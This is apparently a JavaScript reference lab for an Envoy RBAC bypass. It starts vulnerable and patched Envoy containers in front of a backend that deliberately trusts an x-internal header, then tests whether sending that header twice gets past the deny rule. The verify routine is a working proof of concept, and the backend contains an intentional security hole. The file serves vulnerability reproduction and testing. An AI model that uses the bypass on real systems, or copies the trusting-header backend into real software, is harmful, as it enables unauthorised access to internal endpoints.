// Reference lab for Envoy GHSA-ghc4-35x6-crw5 / CVE-2026-26308, on the REAL software (official
// image pinned by digest). Envoy's RBAC filter has a DENY policy for requests that claim
// "x-internal: true" (only internal callers may set it; the edge refuses it from clients). The
// backend reads the header the way many frameworks do: the first value, or the first item of a
// comma-joined list. Vulnerable: envoy v1.37.0, which joins repeated values into "true,true" before
// the exact match, so sending the header twice skips the deny rule while the backend still sees
// "true". Patched: envoy v1.37.1 (the same config), which checks each value and refuses it.
// Also seen while building this lab, and NOT a version difference: one header with the value
// "true,true" passes the exact-match rule on both builds, because a single value with a comma is
// not equal to "true"; the playbook reports that as a configuration weakness.
// Needs Docker. Containers are labelled loid-reference=1 and removed on close.
import { spawnSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import net from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

export const meta = { playbook: 'repeated-header-value-differential', requires: ['docker'] };
const IMAGES = {
  vulnerable: 'envoyproxy/envoy@sha256:d9b4a70739d92b3e28cd407f106b0e90d55df453d7d87773efd22b4429777fe8', // v1.37.0
  patched: 'envoyproxy/envoy@sha256:29496a88fba9c4c9cdef4afe8fec70f536c5ba111b1c2bddbc5436b091ceca33', // v1.37.1
  node: 'node@sha256:4e5e4d771c83a7427bf92fa7706b43a3bb0e0374ff2583319a4af2e46e05e694', // 22.23.5-alpine3.25
};

// the backend: trusts x-internal (first value / first list item), as the edge is meant to strip it
const BACKEND = `
require('node:http').createServer((req, res) => {
  const internal = (req.headers['x-internal'] || '').split(',')[0].trim() === 'true';
  res.setHeader('content-type', 'application/json');
  if (req.url === '/status') return res.end(JSON.stringify({ status: 'ok' }));
  if (req.url.startsWith('/internal/')) {
    if (!internal) { res.statusCode = 403; return res.end(JSON.stringify({ error: 'internal callers only' })); }
    return res.end(JSON.stringify({ config: 'REPEATED-HEADER-MARKER', internal }));
  }
  res.statusCode = 404; res.end(JSON.stringify({ error: 'not found' }));
}).listen(8080);`;

const ENVOY = `static_resources:
  listeners:
    - name: web
      address: { socket_address: { address: 0.0.0.0, port_value: 8000 } }
      filter_chains:
        - filters:
            - name: envoy.filters.network.http_connection_manager
              typed_config:
                "@type": type.googleapis.com/envoy.extensions.filters.network.http_connection_manager.v3.HttpConnectionManager
                stat_prefix: web
                route_config:
                  virtual_hosts:
                    - name: app
                      domains: ["*"]
                      routes:
                        - match: { prefix: "/" }
                          route: { cluster: app }
                http_filters:
                  - name: envoy.filters.http.rbac
                    typed_config:
                      "@type": type.googleapis.com/envoy.extensions.filters.http.rbac.v3.RBAC
                      rules:
                        action: DENY
                        policies:
                          clients-may-not-claim-internal:
                            permissions: [{ any: true }]
                            principals:
                              - header: { name: x-internal, string_match: { exact: "true" } }
                  - name: envoy.filters.http.router
                    typed_config:
                      "@type": type.googleapis.com/envoy.extensions.filters.http.router.v3.Router
  clusters:
    - name: app
      type: STRICT_DNS
      load_assignment:
        cluster_name: app
        endpoints:
          - lb_endpoints:
              - endpoint: { address: { socket_address: { address: app, port_value: 8080 } } }
`;

const docker = (...args) => {
  const r = spawnSync('docker', args, { encoding: 'utf8', timeout: 120_000 });
  if (r.status !== 0) throw new Error(`docker ${args[0]}: ${(r.stderr || r.stdout).trim().slice(0, 300)}`);
  return r.stdout.trim();
};

// raw HTTP/1.1, so a header can be sent twice exactly as written
function raw(base, path, headerLines = []) {
  const u = new URL(base);
  return new Promise((resolve, reject) => {
    const s = net.connect(Number(u.port), u.hostname, () =>
      s.write(`GET ${path} HTTP/1.1\r\nHost: ${u.host}\r\n${headerLines.map((h) => `${h}\r\n`).join('')}Connection: close\r\n\r\n`),
    );
    let buf = '';
    s.on('data', (c) => (buf += c));
    s.on('end', () => {
      const [head, body = ''] = buf.split('\r\n\r\n');
      let json;
      try {
        json = JSON.parse(body);
      } catch {}
      resolve({ status: Number(head.split(' ')[1]), text: body, json });
    });
    s.on('error', reject);
  });
}

export async function start({ patched }) {
  const id = `loid-ref-rephdr-${randomBytes(4).toString('hex')}`;
  const dir = mkdtempSync(join(tmpdir(), 'loid-rephdr-'));
  writeFileSync(join(dir, 'envoy.yaml'), ENVOY);
  const cleanup = () => {
    spawnSync('docker', ['rm', '-f', `${id}-proxy`, `${id}-app`], { stdio: 'ignore' });
    spawnSync('docker', ['network', 'rm', id], { stdio: 'ignore' });
    rmSync(dir, { recursive: true, force: true });
  };
  try {
    docker('network', 'create', '--label', 'loid-reference=1', id);
    docker('run', '-d', '--name', `${id}-app`, '--network', id, '--network-alias', 'app', '--label', 'loid-reference=1', IMAGES.node, 'node', '-e', BACKEND);
    docker('create', '--name', `${id}-proxy`, '--network', id, '--label', 'loid-reference=1', '-p', '127.0.0.1::8000',
      patched ? IMAGES.patched : IMAGES.vulnerable, 'envoy', '-c', '/etc/envoy/envoy.yaml', '-l', 'error');
    docker('cp', join(dir, 'envoy.yaml'), `${id}-proxy:/etc/envoy/envoy.yaml`);
    docker('start', `${id}-proxy`);
    const port = docker('port', `${id}-proxy`, '8000/tcp').split('\n')[0].split(':').pop();
    const url = `http://127.0.0.1:${port}`;
    for (let i = 0; ; i++) {
      try {
        if ((await raw(url, '/status')).status === 200) break;
      } catch {}
      if (i > 100) throw new Error('lab did not become ready');
      await new Promise((r) => setTimeout(r, 200));
    }
    return { url, close: async () => cleanup() };
  } catch (e) {
    cleanup();
    throw e;
  }
}

export async function verify(base) {
  const plain = await raw(base, '/internal/config');
  const once = await raw(base, '/internal/config', ['x-internal: true']);
  const hit = await raw(base, '/internal/config', ['x-internal: true', 'x-internal: true']);
  return {
    control: plain.status === 403 && plain.json?.error === 'internal callers only' && once.status === 403 && /RBAC/i.test(once.text),
    controlEvidence: `/internal/config without the header ${plain.status} (backend), with x-internal: true ${once.status} (${once.text.trim()})`,
    ok: hit.status === 200 && hit.text.includes('REPEATED-HEADER-MARKER'),
    evidence: `x-internal: true sent twice → ${hit.status}${hit.json?.config ? ' (internal config)' : ` ${hit.text.trim().slice(0, 40)}`}`,
    steps: ['header-rule-in-play', 'baseline-control', 'repeat-variants', 'verify'],
  };
}
